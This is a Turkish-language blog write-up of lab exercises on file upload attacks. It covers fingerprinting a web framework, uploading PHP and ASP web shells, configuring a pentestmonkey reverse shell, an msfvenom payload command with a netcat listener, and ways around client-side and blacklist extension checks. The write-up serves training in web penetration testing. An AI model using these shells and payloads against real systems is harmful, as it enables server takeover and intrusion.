# FILE UPLOAD ATTACKS

- **Source URL:** https://medium.com/@mirackucuk595/file-upload-attacks-e5175a653d32?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240604211025/https://medium.com/@mirackucuk595/file-upload-attacks-e5175a653d32
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/5638 (id 5638)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
## FILE UPLOAD ATTACKS

## Intro to File Upload Attacks

Kullanıcı dosyalarının yüklenmesi, web uygulamalarının kullanıcı bilgileriyle genişletilebilirliğini sağlamak için çoğu modern web uygulaması için önemli bir özellik haline gelmiştir. Bir sosyal medya web sitesi kullanıcı profil resimlerinin ve diğer sosyal medyanın yüklenmesine izin verirken, kurumsal bir web sitesi kullanıcıların kurumsal kullanım için PDF ve diğer belgeleri yüklemesine izin verebilir.

Ancak, web uygulaması geliştiricileri bu özelliği etkinleştirirken, son kullanıcıların potansiyel olarak kötü niyetli verilerini web uygulamasının back-end sunucusunda depolamasına izin verme riskini de alırlar. Kullanıcı girdisi ve yüklenen dosyalar doğru bir şekilde filtrelenmez ve doğrulanmazsa, saldırganlar dosya yükleme özelliğinden yararlanarak back-end sunucu üzerinde keyfi komutlar çalıştırmak ve sunucunun kontrolünü ele geçirmek gibi kötü niyetli faaliyetler gerçekleştirebilir.

Dosya yükleme güvenlik açıkları, en son [CVE Raporlarında](https://www.cvedetails.com/vulnerability-list/cweid-434/vulnerabilities.html) da görebileceğimiz gibi, web ve mobil uygulamalarda bulunan en yaygın güvenlik açıkları arasındadır. Ayrıca, bu güvenlik açıklarının çoğunun, güvensiz dosya yüklemenin neden olduğu risk düzeyini gösteren Yüksek veya Kritik güvenlik açıkları olarak puanlandığını da fark edeceğiz.

## File Upload Saldırı Türleri

Dosya yükleme güvenlik açıklarının arkasındaki en yaygın neden, istenmeyen dosya türlerini önlemek için iyi bir şekilde güvence altına alınmamış veya tamamen eksik olabilen zayıf dosya doğrulama ve onaylamadır. Mümkün olan en kötü dosya yükleme güvenlik açığı türü, kimliği doğrulanmamış rastgele dosya yükleme güvenlik açığıdır. Bu tür bir güvenlik açığı ile bir web uygulaması, kimliği doğrulanmamış herhangi bir kullanıcının herhangi bir dosya türünü yüklemesine izin vererek, herhangi bir kullanıcının back-end sunucusunda kod çalıştırmasına izin vermekten bir adım öteye gider.

Birçok web geliştiricisi, yüklenen dosyanın uzantısını veya içeriğini doğrulamak için çeşitli test türleri kullanır. Ancak, bu modülde göreceğimiz gibi, eğer bu filtreler güvenli değilse, onları atlatabilir ve saldırılarımızı gerçekleştirmek için keyfi dosya yüklemelerine ulaşabiliriz.

Rastgele dosya yüklemelerinin neden olduğu en yaygın ve kritik saldırı, bir web shell yükleyerek veya reverse shell gönderen bir script yükleyerek back-end sunucu üzerinden uzaktan komut çalıştırma elde etmektir. Bir sonraki bölümde tartışacağımız gibi bir Web shell, belirlediğimiz herhangi bir komutu çalıştırmamıza izin verir ve sistemi kolayca numaralandırmak ve ağı daha fazla istismar etmek için etkileşimli bir shell’e dönüştürülebilir. Makinemizdeki bir dinleyiciye bir reverse shell gönderen bir script yüklemek ve bu şekilde remote server ile etkileşime geçmek de mümkün olabilir.

Bazı durumlarda, rastgele dosya yükleme olanağımız olmayabilir ve yalnızca belirli bir dosya türünü yükleyebiliriz. Bu durumlarda bile, web uygulamasında belirli güvenlik korumaları eksikse, dosya yükleme işlevinden yararlanmak için gerçekleştirebileceğimiz çeşitli saldırılar vardır.

Bu saldırılara örnek olarak şunlar verilebilir:

- XSS veya XXE gibi diğer güvenlik açıklarını ortaya çıkarmak.
- Back-end sunucuda Hizmet Reddi’ne (DoS) neden olmak.
- Kritik sistem dosyalarının ve konfigürasyonlarının üzerine yazmak.
- Ve diğerleri.

Son olarak, bir dosya yükleme güvenlik açığı sadece güvensiz fonksiyonların yazılmasından değil, aynı zamanda bu saldırılara karşı savunmasız olabilecek eski kütüphanelerin kullanılmasından da kaynaklanır. Modülün sonunda, web uygulamalarımızı en yaygın dosya yükleme saldırılarına karşı güvence altına almak için çeşitli ipuçları ve uygulamaların yanı sıra gözden kaçırabileceğimiz dosya yükleme güvenlik açıklarını önlemek için başka öneriler de sunacağız.

## Eksik Doğrulama

Dosya yükleme güvenlik açığının en temel türü, web uygulamasının yüklenen dosyalar üzerinde herhangi bir doğrulama filtresine sahip olmadığı ve varsayılan olarak herhangi bir dosya türünün yüklenmesine izin verdiği durumlarda ortaya çıkar.

Bu tür güvenlik açığı olan web uygulamalarında, web shell’imizi ya da reverse shell script’imizi doğrudan web uygulamasına yükleyebilir ve ardından sadece yüklenen script’i ziyaret ederek web shell’imizle etkileşime geçebilir ya da reverse shell’i gönderebiliriz.

## Keyfi Dosya Yükleme

Bu bölümündeki alıştırmaya başlayalım ve web uygulamasına kişisel dosyalar yüklememize izin veren bir Employee File Manager web uygulaması göreceğiz:

Web uygulaması hangi dosya türlerine izin verildiğinden bahsetmiyor ve istediğimiz herhangi bir dosyayı sürükleyip bırakabiliyoruz ve .php dosyaları da dahil olmak üzere yükleme formunda adı görünecektir:

Ayrıca, bir dosya seçmek için forma tıklarsak, dosya türü için All Files (Tüm Dosyalar) yazdığı için dosya seçici iletişim kutusu herhangi bir dosya türü belirtmez; bu da web uygulaması için herhangi bir kısıtlama veya sınırlama belirtilmediğini gösterebilir:

Tüm bunlar bize programın front-end’de herhangi bir dosya türü kısıtlaması olmadığını ve back-end’de herhangi bir kısıtlama belirtilmediyse, back-end sunucusuna rastgele dosya türleri yükleyerek üzerinde tam kontrol sağlayabileceğimizi söylüyor.

## Web Framework’ün Tanımlanması

Back-end sunucusuna herhangi bir dosya türünü yükleyip yükleyemeyeceğimizi test etmek için kötü amaçlı bir betik yüklememiz ve bunu back-end sunucusunu istismar etmek için kullanıp kullanamayacağımızı test etmemiz gerekir. Birçok türde betik, rastgele dosya yükleme yoluyla web uygulamalarını istismar etmemize yardımcı olabilir, en yaygın olarak bir Web Shell betiği ve bir Reverse Shell betiği.

Bir Web Shell, shell komutlarını kabul ederek ve çıktılarını web tarayıcısı içinde bize geri yazdırarak back-end sunucusuyla etkileşim kurmamız için bize kolay bir yöntem sağlar. Bir web shell, back-end sunucusunda sistem komutlarını çalıştırmak için platforma özel fonksiyonlar ve komutlar çalıştırdığından, web sunucusunu çalıştıran aynı programlama dilinde yazılmalıdır, bu da web shell’leri platformlar arası olmayan komut dosyaları haline getirir. Bu nedenle, ilk adım web uygulamasını hangi dilin çalıştırdığını belirlemek olacaktır.

Bu genellikle nispeten basittir, çünkü URL’lerde web sayfası uzantısını sıklıkla görebiliriz, bu da web uygulamasını çalıştıran programlama dilini ortaya çıkarabilir. Ancak, bazı web framework’lerinde ve web dillerinde, URL’leri web sayfalarına eşlemek için Web Routes kullanılır, bu durumda web sayfası uzantısı gösterilmeyebilir. Ayrıca, yüklenen dosyalarımız doğrudan yönlendirilebilir veya erişilebilir olmayabileceğinden, dosya yükleme kullanımı da farklı olacaktır.

Web uygulamasının hangi dilde çalıştığını belirlemenin kolay bir yöntemi /index.ext sayfasını ziyaret etmektir; burada ext yerine php, asp, aspx gibi çeşitli yaygın web uzantılarını kullanarak bunlardan herhangi birinin var olup olmadığını görebiliriz.

Örneğin, aşağıdaki alıştırmamızı ziyaret ettiğimizde, dizin sayfası genellikle varsayılan olarak gizli olduğundan URL’sini [http://SERVER\_IP:PORT/](http://SERVER_IP:PORT/) olarak görürüz. Ancak, [http://SERVER\_IP:PORT/index.php](http://SERVER_IP:PORT/index.php) adresini ziyaret etmeyi denersek, aynı sayfayı alırız, bu da bunun gerçekten bir PHP web uygulaması olduğu anlamına gelir. Elbette bunu manuel olarak yapmamıza gerek yoktur, çünkü ilerleyen bölümlerde göreceğimiz gibi, [Web Uzantıları](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt) kelime listesini kullanarak dosya uzantısını fuzzing için Burp Intruder gibi bir araç kullanabiliriz. Ancak bu yöntem her zaman doğru olmayabilir, çünkü web uygulaması dizin sayfalarını kullanmayabilir veya birden fazla web uzantısı kullanabilir.

Tüm büyük tarayıcılar için mevcut olan [Wappalyzer](https://www.wappalyzer.com/) uzantısını kullanmak gibi birkaç başka teknik, web uygulamasını çalıştıran teknolojileri tanımlamaya yardımcı olabilir. Tarayıcımıza eklendikten sonra, web uygulamasını çalıştıran tüm teknolojileri görüntülemek için simgesine tıklayabiliriz:

Gördüğümüz gibi, uzantı bize yalnızca web uygulamasının PHP üzerinde çalıştığını söylemekle kalmadı, aynı zamanda web sunucusunun türünü ve sürümünü, backend işletim sistemini ve kullanılan diğer teknolojileri de belirledi. Bu uzantılar bir web sızma test uzmanının cephaneliğinde çok önemlidir, ancak web framework’ünü tanımlamak için daha önce tartıştığımız yöntem gibi alternatif manuel yöntemleri bilmek her zaman daha iyidir.

Web framework’ünü belirlemek için Burp/ZAP tarayıcıları veya diğer Web Güvenlik Açığı Değerlendirme araçları gibi web tarayıcıları da çalıştırabiliriz. Sonunda, web uygulamasını çalıştıran dili belirledikten sonra, web uygulamasını istismar etmek ve back-end sunucusu üzerinde uzaktan kontrol elde etmek için aynı dilde yazılmış kötü amaçlı bir komut dosyası yükleyebiliriz.

## Güvenlik Açığı Tanımlama

Artık web uygulamasını çalıştıran web framework’ünü ve programlama dilini belirlediğimize göre, aynı uzantıya sahip bir dosya yükleyip yükleyemeyeceğimizi test edebiliriz. Rastgele PHP dosyaları yükleyip yükleyemeyeceğimizi belirlemek için ilk test olarak, yüklediğimiz dosyayla PHP kodunu çalıştırıp çalıştıramayacağımızı test etmek için basit bir Merhaba Dünya betiği oluşturalım.

Bunu yapmak için, test.php dosyasına **\<?php echo “Hello World”;?>** yazacağız ve web uygulamasına yüklemeyi deneyeceğiz:

Dosya başarıyla yüklendi şeklinde bir mesaj aldığımız için dosya başarıyla yüklenmiş gibi görünüyor, bu da web uygulamasının back-end’de herhangi bir dosya doğrulaması yapmadığı anlamına geliyor. Şimdi Download (İndir) düğmesine tıklayabiliriz ve web uygulaması bizi yüklediğimiz dosyaya götürecektir:

Gördüğümüz gibi, sayfa Merhaba HTB mesajımızı yazdırıyor, bu da echo fonksiyonunun dizgimizi yazdırmak için çalıştırıldığı ve backend sunucusunda PHP kodunu başarıyla çalıştırdığımız anlamına geliyor. Eğer sayfa PHP kodunu çalıştıramasaydı, kaynak kodumuzun sayfaya yazdırıldığını görecektik.

Bir sonraki bölümde, back-end sunucu üzerinde kod çalıştırmak ve kontrolü ele geçirmek için bu güvenlik açığından nasıl yararlanacağımızı göreceğiz.

Soru : Back-end sunucusunda (hostname) komutunu çalıştıran bir PHP betiği yüklemeye çalışın ve bunun ilk kelimesini cevap olarak gönderin.

Cevap :

## Makine Çözümü -1

1- İlk olarak nano aracından bir php betiği yazalım .

2-Hedef sisteme bu betiği yükleyelim.

3-Yüklediğimiz betiğin adresine gidelim ve bayrağımızı alalım .

## Upload Exploitation

Bu web uygulamasını istismar etmenin son adımı, web shell veya reverse shell script gibi web uygulamasıyla aynı dilde kötü amaçlı bir script yüklemektir. Kötü amaçlı scriptimizi yükledikten ve bağlantısını ziyaret ettikten sonra, back-end sunucunun kontrolünü ele geçirmek için onunla etkileşime geçebilmeliyiz.

## Web Shells

Dizin geçişi veya dosya aktarımı gibi kullanışlı özellikler sağlayan birçok mükemmel web shell’i bulabiliriz. PHP için iyi bir seçenek, terminal benzeri, yarı etkileşimli bir web kabuğu sağlayan [phpbash’tır](https://github.com/Arrexel/phpbash). Ayrıca SecLists, [PwnBox’ta](https://github.com/danielmiessler/SecLists/tree/master/Web-Shells) /opt/useful/SecLists/Web-Shells dizininde bulunabilecek farklı frameworkler ve diller için çok sayıda web shell sağlar.

Web uygulamamızın dili için (bizim durumumuzda PHP) bu web shell’lerden herhangi birini indirebilir, ardından savunmasız yükleme özelliği aracılığıyla yükleyebilir ve web shell ile etkileşimde bulunmak için yüklenen dosyayı ziyaret edebiliriz. Örneğin, phpbash’ten phpbash.php dosyasını web uygulamamıza yüklemeyi deneyelim ve ardından Download düğmesine tıklayarak bağlantısına gidelim:

Gördüğümüz gibi, bu web shell terminal benzeri bir deneyim sunar, bu da daha fazla istismar için back-end sunucusunu numaralandırmayı çok kolaylaştırır.

## Özel Web Shell Yazma

Çevrimiçi kaynaklardan web shell’leri kullanmak harika bir deneyim sağlayabilse de, basit bir web shell’i manuel olarak nasıl yazacağımızı da bilmeliyiz. Bunun nedeni, bazı sızma testleri sırasında çevrimiçi araçlara erişimimiz olmayabilir, bu nedenle gerektiğinde bir tane oluşturabilmemiz gerekir.

Örneğin PHP web uygulamalarında, sistem komutlarını çalıştıran ve çıktılarını yazdıran system() fonksiyonunu kullanabilir ve cmd parametresini $\_REQUEST\[‘cmd’\] ile aşağıdaki gibi iletebiliriz:

`<?php system($_REQUEST['cmd']); ?>`
Yukarıdaki betiği shell.php’ye yazıp web uygulamamıza yüklersek, sistem komutlarını aşağıdaki gibi ?cmd= GET parametresiyle (örneğin ?cmd=id) çalıştırabiliriz:

Bu, çevrimiçi bulabileceğimiz diğer web shell’leri kadar kullanımı kolay olmayabilir, ancak yine de komutları göndermek ve çıktılarını almak için etkileşimli bir yöntem sağlar. Bazı web sızma testleri sırasında mevcut tek seçenek olabilir.

İpucu: Bu özel web shell’i bir tarayıcıda kullanıyorsak, \[CTRL+U\]’ya tıklayarak source-view’i kullanmak en iyisi olabilir, çünkü source-view komut çıktısını terminalde gösterileceği gibi gösterir, çıktının nasıl biçimlendirildiğini etkileyebilecek herhangi bir HTML oluşturma olmadan.

Web shell’leri PHP’ye özel değildir ve aynı şey diğer web framework’leri için de geçerlidir, tek fark sistem komutlarını çalıştırmak için kullanılan fonksiyonlardır. .NET web uygulamaları için, cmd parametresini eval() fonksiyonuna request(‘cmd’) ile aktarabiliriz ve bu fonksiyon da ?cmd= ile belirtilen komutu çalıştırmalı ve çıktısını aşağıdaki gibi yazdırmalıdır:

`<% eval request('cmd') %>`
İnternette, birçoğu web sızma testi amacıyla kolayca ezberlenebilen çeşitli başka web shell’leri bulabiliriz. Bazı durumlarda web shell’lerinin çalışmayabileceği unutulmamalıdır. Bunun nedeni, web sunucusunun web shell tarafından kullanılan bazı işlevlerin (örn. system()) kullanımını engellemesi veya diğer nedenlerin yanı sıra bir Web Uygulaması Güvenlik Duvarı olabilir. Bu durumlarda, bu güvenlik önlemlerini aşmak için gelişmiş teknikler kullanmamız gerekebilir.

## Reverse Shell

Son olarak, savunmasız yükleme işlevi aracılığıyla reverse shell’leri nasıl alabileceğimizi görelim. Bunu yapmak için, web uygulamasının dilinde bir reverse shell betiği indirerek başlamalıyız. PHP için güvenilir bir reverse shell [pentestmonkey](https://github.com/pentestmonkey/php-reverse-shell) PHP reverse shell’dir. Ayrıca, daha önce bahsettiğimiz [SecLists](https://github.com/danielmiessler/SecLists/tree/master/Web-Shells) de çeşitli diller ve web frameworkleri için reverse shell scriptleri içermektedir ve reverse shell almak için bunlardan herhangi birini kullanabiliriz.

Yukarıdaki reverse shell betiklerinden birini indirelim, örneğin pentestmonkey, ve daha sonra betiğin bağlanacağı IP ve dinleme PORT’umuzu girmek için bir metin düzenleyicide açalım. Pentestmonkey betiği için 49. ve 50. satırları değiştirebilir ve makinemizin IP/PORT’unu girebiliriz:

```
$ip = 'OUR_IP';     // CHANGE THIS
$port = OUR_PORT;   // CHANGE THIS
```
Daha sonra, makinemizde bir netcat dinleyicisi başlatabilir (yukarıdaki bağlantı noktasıyla), betiğimizi web uygulamasına yükleyebilir ve ardından betiği çalıştırmak ve reverse shell bağlantısı almak için bağlantısını ziyaret edebiliriz:

```
M1R4CKCK@htb[/htb]$ nc -lvnp OUR_PORT
listening on [any] OUR_PORT ...
connect to [OUR_IP] from (UNKNOWN) [188.166.173.208] 35232
# id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
Gördüğümüz gibi, savunmasız web uygulamasını barındıran back-end sunucusundan başarılı bir şekilde geri bağlantı aldık, bu da daha fazla istismar için onunla etkileşime girmemize izin veriyor. Aynı konsept diğer web frameworkleri ve dilleri için de kullanılabilir, tek fark kullandığımız reverse shell script’tir.

## Özel Reverse Shell Komut Dosyaları Oluşturma

Tıpkı web shell’lerde olduğu gibi, kendi reverse shell script’lerimizi de oluşturabiliriz. Aynı önceki sistem fonksiyonunu kullanmak ve ona bir reverse shell komutu iletmek mümkün olsa da, bu her zaman çok güvenilir olmayabilir, çünkü komut birçok nedenden dolayı başarısız olabilir, tıpkı diğer reverse shell komutları gibi.

Bu yüzden makinemize bağlanmak için çekirdek web framework fonksiyonlarını kullanmak her zaman daha iyidir. Ancak, bunu ezberlemek bir web shell komut dosyası kadar kolay olmayabilir. Neyse ki msfvenom gibi araçlar birçok dilde reverse shell betiği oluşturabilir ve hatta bazı kısıtlamaları aşmaya çalışabilir. PHP için bunu aşağıdaki gibi yapabiliriz:

```
M1R4CKCK@htb[/htb]$ msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw > reverse.php
...SNIP...
Payload size: 3033 bytes
```
reverse.php betiğimiz oluşturulduktan sonra, yukarıda belirttiğimiz portta bir kez daha bir netcat dinleyicisi başlatabilir, reverse.php betiğini yükleyebilir ve bağlantısını ziyaret edebiliriz ve bir reverse shell de almalıyız:

```
M1R4CKCK@htb[/htb]$ nc -lvnp OUR_PORT
listening on [any] OUR_PORT ...
connect to [OUR_IP] from (UNKNOWN) [181.151.182.286] 56232
# id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
Benzer şekilde, birkaç dil için reverse shell betikleri oluşturabiliriz. Birçok reverse shell yükünü -p bayrağı ile kullanabilir ve çıktı dilini -f bayrağı ile belirleyebiliriz.

Reverse shell’ler, ele geçirilen sunucuyu kontrol etmek için en etkileşimli yöntemi sağladıkları için her zaman web shell’lere tercih edilse de, her zaman çalışmayabilir ve bunun yerine web shell’lere güvenmek zorunda kalabiliriz. Bunun çeşitli nedenleri olabilir, örneğin back-end ağında giden bağlantıları engelleyen bir güvenlik duvarı olması veya web sunucusunun bize geri bağlantı başlatmak için gerekli işlevleri devre dışı bırakması gibi.

## Makine Çözümü -2

Soru : Bir web shell yüklemek ve /flag.txt içeriğini almak için yükleme özelliğinden yararlanmayı deneyin

1- İlk olarak nano editöründen bir web shell oluşturalım

2- Oluşturduğumuz web shell’i hedef sisteme yükleyelim .

3- Yükledikten sonra ?cmd= ile komut çalıştırmayı deneyelim . ( Deneme olarak id komutu çalıştırılmıştır.)

4- Komutumuz çalışıyor şimdi ise flag.txt dosyamızı aramak için find komutunu kullanabiliriz. (Bazı durumlarda komutumuzu url encode ile dönüştürmemiz gerekebilir şuanki hedefte dönüştürmeye gerek yok . )

5- Flag.txt dosyası bulunduğumuz dizinde olduğunu keşfettik kalan tek şey okumak .

## Client Tarafı Doğrulama

Birçok web uygulaması, yüklemeden önce seçilen dosya biçimini doğrulamak için yalnızca front-end JavaScript koduna güvenir ve dosya gerekli biçimde değilse (örneğin, bir resim değilse) yükleme yapmaz.

Ancak, dosya formatı doğrulaması istemci tarafında gerçekleştiğinden, doğrudan sunucuyla etkileşime girerek ve front-end doğrulamalarını tamamen atlayarak bunu kolayca atlayabiliriz. Ayrıca, tarayıcımızın geliştirme araçları aracılığıyla front-end kodunu değiştirerek herhangi bir doğrulamayı devre dışı bırakabiliriz.

## Client Tarafı Doğrulama

Bu bölümdeki alıştırma, sosyal medya web uygulamaları gibi kullanıcı profili özelliklerini kullanan web uygulamalarında sıklıkla görülen temel bir Profil Görüntüsü işlevini göstermektedir:

Ancak, bu kez, dosya seçim iletişim kutusunu aldığımızda, iletişim kutusu yalnızca görüntü biçimleriyle sınırlı göründüğü için PHP betiklerimizi göremiyoruz (veya gri renkte olabilir):

Yine de PHP betiğimizi seçmek için Tüm Dosyalar seçeneğini seçebiliriz, ancak bunu yaptığımızda (Yalnızca resimlere izin verilir!) şeklinde bir hata mesajı alırız ve Yükle düğmesi devre dışı kalır:

Bu, bir tür dosya türü doğrulaması olduğunu gösterir, bu nedenle önceki bölümde yaptığımız gibi yükleme formu aracılığıyla bir web shell’i yükleyemeyiz. Neyse ki, dosyamızı seçtikten sonra sayfa yenilenmediği veya herhangi bir HTTP isteği göndermediği için tüm doğrulama front end’de gerçekleşiyor gibi görünüyor. Dolayısıyla, bu client tarafı doğrulamaları üzerinde tam kontrole sahip olabilmeliyiz.

İstemci tarafında çalışan tüm kodlar bizim kontrolümüz altındadır. Web sunucusu front-end kodunu göndermekten sorumluyken, front-end kodunun işlenmesi ve yürütülmesi tarayıcımızda gerçekleşir. Web uygulaması back-end’de bu doğrulamalardan herhangi birini uygulamazsa, herhangi bir dosya türünü yükleyebilmemiz gerekir.

Daha önce de belirtildiği gibi, bu korumaları atlamak için ya back-end sunucusuna yapılan yükleme isteğini değiştirebiliriz ya da bu tür doğrulamalarını devre dışı bırakmak için front-end kodunu manipüle edebiliriz.

## Back-end Talep Değişikliği

Burp üzerinden normal bir isteği inceleyerek başlayalım. Bir resim seçtiğimizde, bunun profil resmimiz olarak yansıtıldığını ve Yükle’ye tıkladığımızda profil resmimizin güncellendiğini ve yenilemeler boyunca kalıcı olduğunu görüyoruz. Bu, resmimizin sunucuya yüklendiğini ve şimdi bize geri gösterildiğini gösterir:

Burp ile yükleme isteğini yakalarsak, web uygulaması tarafından aşağıdaki isteğin gönderildiğini görürüz:

Web uygulaması /upload.php adresine standart bir HTTP yükleme isteği gönderiyor gibi görünüyor. Bu şekilde, artık front-end tip doğrulama kısıtlamaları olmadan bu isteği ihtiyaçlarımızı karşılayacak şekilde değiştirebiliriz. Back-end sunucusu yüklenen dosya türünü doğrulamazsa, teorik olarak herhangi bir dosya türü/içeriği gönderebilmemiz gerekir ve bu dosya sunucuya yüklenir.

İstekteki iki önemli kısım filename=”HTB.png” ve isteğin sonundaki dosya içeriğidir. Eğer dosya adını shell.php olarak değiştirirsek ve içeriği de önceki bölümde kullandığımız web shell olarak değiştirirsek; bir resim yerine bir PHP web shell yüklemiş oluruz.

Öyleyse, başka bir resim yükleme isteği yakalayalım ve ardından bunu uygun şekilde değiştirelim:

Not: Yüklenen dosyanın Content-Type’ını da değiştirebiliriz, ancak bu aşamada bu önemli bir rol oynamayacaktır, bu yüzden değiştirmeyeceğiz.

Gördüğümüz gibi, yükleme isteğimiz gerçekleşti ve yanıt olarak File başarıyla yüklendi. Artık yüklediğimiz dosyayı ziyaret edebilir, onunla etkileşime geçebilir ve uzaktan kod çalıştırma elde edebiliriz.

## Front-end Doğrulamayı Devre Dışı Bırakma

Client taraflı doğrulamaları atlamanın bir başka yöntemi de front-end kodunu manipüle etmektir. Bu işlevler tamamen web tarayıcımız içinde işlendiğinden, bunlar üzerinde tam kontrole sahibiz. Dolayısıyla, bu komut dosyalarını değiştirebilir veya tamamen devre dışı bırakabiliriz. Ardından, isteklerimizi yakalamak ve değiştirmek için Burp kullanmamıza gerek kalmadan herhangi bir dosya türünü yüklemek için yükleme işlevini kullanabiliriz.

Başlamak için, tarayıcının Page Inspector’ını açmak için \[CTRL+SHIFT+C\] tuşlarına tıklayabilir ve ardından yükleme formu için dosya seçiciyi tetiklediğimiz profil resmine tıklayabiliriz:

Bu, 18. satırdaki aşağıdaki HTML dosyası girdisini vurgulayacaktır:

`<input type="file" name="uploadFile" id="uploadFile" onchange="checkFile(this)" accept=".jpg,.jpeg,.png">`
Burada, dosya girişinin dosya seçim iletişim kutusunda izin verilen dosya türleri olarak (.jpg,.jpeg,.png) belirttiğini görüyoruz. Ancak, bunu kolayca değiştirebilir ve daha önce yaptığımız gibi All Files’ı seçebiliriz, bu nedenle sayfanın bu bölümünü değiştirmek gereksizdir.

Daha ilginç olan kısım ise onchange=”checkFile(this)”, bir dosya seçtiğimizde dosya türü doğrulaması yapıyor gibi görünen bir JavaScript kodu çalıştırıyor. Bu fonksiyonun ayrıntılarını almak için \[CTRL+SHIFT+K\] tuşlarına tıklayarak tarayıcının Konsoluna gidebilir ve ardından ayrıntılarını almak için fonksiyonun adını (checkFile) yazabiliriz:

```
function checkFile(File) {
...SNIP...
    if (extension !== 'jpg' && extension !== 'jpeg' && extension !== 'png') {
        $('#error_message').text("Only images are allowed!");
        File.form.reset();
        $("#submit").attr("disabled", true);
    ...SNIP...
    }
}
```
Bu fonksiyondan alacağımız en önemli şey, dosya uzantısının bir resim olup olmadığını kontrol ettiği ve değilse, daha önce gördüğümüz hata mesajını (Yalnızca resimlere izin verilir!) yazdırdığı ve Yükle düğmesini devre dışı bıraktığı yerdir. PHP’yi izin verilen uzantılardan biri olarak ekleyebilir veya uzantı kontrolünü kaldırmak için işlevi değiştirebiliriz.

Neyse ki, JavaScript kodu yazmamıza ve değiştirmemize gerek yok. Birincil kullanımı dosya türü doğrulaması gibi göründüğünden bu işlevi HTML kodundan kaldırabiliriz ve kaldırmak hiçbir şeyi bozmayacaktır.

Bunu yapmak için denetçimize geri dönebilir, profil resmine tekrar tıklayabilir, 18. satırdaki fonksiyon adına (checkFile) çift tıklayabilir ve silebiliriz:

İpucu: Aynı işlemi accept=”.jpg,.jpeg,.png” ifadesini kaldırmak için de yapabilirsiniz, böylece dosya seçim iletişim kutusunda PHP kabuğunun seçilmesi kolaylaşacaktır, ancak daha önce de belirtildiği gibi bu zorunlu değildir.

Dosya girdisinden checkFile işlevi kaldırıldığında, PHP web shell’imizi dosya seçim iletişim kutusundan seçebilmeli ve önceki bölümde yaptığımıza benzer şekilde hiçbir doğrulama olmadan normal şekilde yükleyebilmeliyiz.

Not: Kaynak kodda yaptığımız değişiklik geçicidir ve yalnızca istemci tarafında değiştirdiğimiz için sayfa yenilemelerinde kalıcı olmayacaktır. Ancak, tek ihtiyacımız istemci tarafı doğrulamayı atlamak olduğundan, bu amaç için yeterli olacaktır.

Yukarıdaki yöntemlerden birini kullanarak web shell’imizi yükledikten sonra sayfayı yenilediğimizde, \[CTRL+SHIFT+C\] ile Sayfa Denetçisini bir kez daha kullanabilir, profil resmine tıklayabilir ve yüklediğimiz web shell’in URL’sini görebiliriz:

`<img src="/profile_images/shell.php" class="profile-image" id="profile-image">`
Yukarıdaki bağlantıya tıklayabilirsek, back-end sunucusunda komutları çalıştırmak için etkileşimde bulunabileceğimiz yüklenmiş web shell’imize ulaşacağız:

Not: Gösterilen adımlar Firefox için geçerlidir, çünkü diğer tarayıcılar kaynağa yerel değişiklikler uygulamak için Chrome’daki geçersiz kılma kullanımı gibi biraz farklı yöntemlere sahip olabilir.

## Makine Çözümü -3

Soru : Yukarıdaki alıştırmada client-side dosya türü doğrulamalarını atlamayı deneyin, ardından /flag.txt dosyasını okumak için bir web shell yükleyin .

1- asd.png adlı dosyamızı oluşturduk ve içine web shellimizi yerleştirdik.

2- Hedef sisteme yükleyelim ve brup suitden isteğimizi yakalayalım .

3- İsteğimizi yakaldıktan sonra asd5.png dosyasının uzantısını değiştirip asd5.php yapalım.

4- İsteğimizin hangi uzantıda olduğunu profil fotoğrafın kaynak koduna bakarak tespit edebiliriz.

5- ?cmd= ifadesi ile kodumuzu shell’imizin çalışıp çalışmadığını kontrol edelim.

6- find komutu ile bayrağımızın yerini tespit edelim . (find / -name flag.txt)

7- Son olarak cat komutu ile bayrağımızı okuyalım .

## Blacklist Filters

Önceki bölümde, tür doğrulama kontrollerini yalnızca front-end’de (yani istemci tarafında) uygulayan bir web uygulaması örneği gördük, bu da bu kontrolleri atlamayı önemsiz hale getirdi. Bu nedenle, güvenlikle ilgili tüm kontrollerin saldırganların doğrudan manipüle edemeyeceği backend sunucusunda uygulanması her zaman tavsiye edilir.

Yine de, arka uç sunucudaki tür doğrulama kontrolleri güvenli bir şekilde kodlanmamışsa, bir saldırgan bunları atlamak ve PHP dosya yüklemelerine ulaşmak için birden fazla teknik kullanabilir.

Bu bölümde bulduğumuz alıştırma, bir önceki bölümde gördüğümüze benzer, ancak web betiklerinin yüklenmesini önlemek için izin verilmeyen uzantıların bir balck listesine sahiptir. Yaygın uzantılardan oluşan bir blacklist kullanmanın keyfi dosya yüklemelerini engellemek için neden yeterli olmayabileceğini göreceğiz ve bunu aşmak için çeşitli yöntemleri tartışacağız.

## Blacklisting Extensions

Bir PHP betiğini back-end sunucusuna yüklemek için önceki bölümde öğrendiğimiz client-side bypass’larından birini deneyerek başlayalım. Burp ile bir resim yükleme isteğini keseceğiz, dosya içeriğini ve dosya adını PHP betiğimizinkilerle değiştireceğiz ve isteği ileteceğiz:

Gördüğümüz gibi, Extension not allowed aldığımız için saldırımız bu sefer başarılı olamadı. Bu, web uygulamasının front end doğrulamalarına ek olarak back end’de bir çeşit dosya türü doğrulamasına sahip olabileceğini gösterir.

Back-end’de bir dosya uzantısını doğrulamanın genellikle iki yaygın biçimi vardır:

1. Türlerin blacklist’e karşı test edilmesi
2. Türlerin whitelist’e karşı test etme

Ayrıca doğrulama, tür eşleşmesi için dosya türünü veya dosya içeriğini de kontrol edebilir. Bunlar arasında en zayıf doğrulama biçimi, yükleme isteğinin engellenip engellenmeyeceğini belirlemek için dosya uzantısını bir blacklist uzantısına karşı test etmektir. Örneğin, aşağıdaki kod parçası yüklenen dosya uzantısının PHP olup olmadığını kontrol eder ve PHP ise isteği düşürür:

```
$fileName = basename($_FILES["uploadFile"]["name"]);
$extension = pathinfo($fileName, PATHINFO_EXTENSION);
$blacklist = array('php', 'php7', 'phps');
if (in_array($extension, $blacklist)) {
    echo "File type not allowed";
    die();
}
```
